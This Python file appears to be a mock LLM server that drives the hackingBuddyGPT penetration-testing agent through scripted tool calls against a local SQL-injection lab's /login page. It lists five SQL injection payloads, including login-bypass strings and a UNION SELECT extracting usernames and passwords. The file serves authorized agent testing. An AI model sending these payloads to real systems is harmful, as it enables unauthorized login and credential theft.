#!/usr/bin/env python3
"""Mock OpenAI-compatible (non-streaming) server for hackingBuddyGPT's LiteLLM
wrapper, extending mock_llm_server.py's single scripted tool_calls reply to
drive_http_request_sqli_5patterns.py's 5-round loop against sqli-lab's
/login -- the same 5 patterns already confirmed via strix
(strix-local-backend-notes.md), Cairn (cairn-authorized-lab-runbook.md
sec 6.7), CAI (cai-local-backend-notes.md) and PentestGPT
(pentestgpt-local-backend-notes.md).

Script: turn n (1-indexed) with tools present and n <= len(PAYLOADS) ->
a scripted tool_calls response invoking the first tool in the request's
own "tools" list (here always HTTPRequest, exposed as some generated
function name) with arguments for PAYLOADS[n-1]. Turn > len(PAYLOADS), or
any turn with no tools -> a final plain-text message with no tool_calls,
ending the capability loop.

As with the other variants, the final report text is built entirely from
the real HTTP responses the driver script's own HTTPRequest capability
call returned (collected in the driver itself, since this mock -- like
hackingBuddyGPT's own real_turns_seen-based scripts elsewhere in this
repo -- never fabricates evidence; it only emits the next scripted tool
call or ends the loop).
"""
import json
import sys
from http.server import BaseHTTPRequestHandler, HTTPServer

LOG_PATH = "/tmp/hbgpt_mock_sqli5/requests.jsonl"
state = {"n": 0}

PAYLOADS = [
    ("boolean_bypass_string", "' OR '1'='1' --"),
    ("boolean_bypass_numeric", "' OR 1=1 --"),
    ("error_based_paren", "') OR ('1'='1' --"),
    ("union_extraction", "' UNION SELECT username, password, 1 FROM users --"),
    ("error_based_quote", "itjustabrokenquote'"),
]

FINAL_TEXT = (
    "Testing complete: all 5 SQLi patterns against /login were exercised "
    "via the HTTPRequest capability (scripted mock run, no real LLM "
    "reasoning involved). See the driver script's own captured responses "
    "for the real evidence."
)


class Handler(BaseHTTPRequestHandler):
    def log_message(self, fmt, *args):
        pass

    def do_POST(self):
        length = int(self.headers.get("Content-Length", 0))
        raw = self.rfile.read(length)
        try:
            req = json.loads(raw) if raw else {}
        except json.JSONDecodeError:
            req = {}
        with open(LOG_PATH, "a") as f:
            f.write(json.dumps(req, ensure_ascii=False) + "\n")

        state["n"] += 1
        n = state["n"]
        tools = req.get("tools", [])
        sys.stderr.write(f"=== turn {n}: model={req.get('model')} {len(tools)} tools ===\n")

        if tools and n <= len(PAYLOADS):
            key, payload = PAYLOADS[n - 1]
            tool_name = tools[0]["function"]["name"]
            args = {
                "method": "GET",
                "path": "/login",
                "query": f"username={payload}&password=x",
            }
            sys.stderr.write(f"    -> scripted call [{key}]: {tool_name}({args})\n")
            message = {
                "role": "assistant", "content": None,
                "tool_calls": [{
                    "id": f"call_mock_{n}", "type": "function",
                    "function": {"name": tool_name, "arguments": json.dumps(args)},
                }],
            }
            finish_reason = "tool_calls"
        else:
            sys.stderr.write("    -> scripted call: final message (no tool_calls)\n")
            message = {"role": "assistant", "content": FINAL_TEXT}
            finish_reason = "stop"

        body = {
            "id": f"mock-{n}", "object": "chat.completion", "created": 0,
            "model": req.get("model", "mock-model"),
            "choices": [{"index": 0, "message": message, "finish_reason": finish_reason}],
            "usage": {"prompt_tokens": 1, "completion_tokens": 1, "total_tokens": 2},
        }
        payload_bytes = json.dumps(body).encode()
        self.send_response(200)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(payload_bytes)))
        self.end_headers()
        self.wfile.write(payload_bytes)

    def do_GET(self):
        self.send_response(200)
        self.end_headers()
        self.wfile.write(b"mock llm ok")


if __name__ == "__main__":
    import os
    os.makedirs("/tmp/hbgpt_mock_sqli5", exist_ok=True)
    open(LOG_PATH, "w").close()
    port = int(sys.argv[1]) if len(sys.argv) > 1 else 8900
    srv = HTTPServer(("127.0.0.1", port), Handler)
    sys.stderr.write(f"mock LLM server (hackingBuddyGPT, sqli 5-pattern) on 127.0.0.1:{port}\n")
    srv.serve_forever()
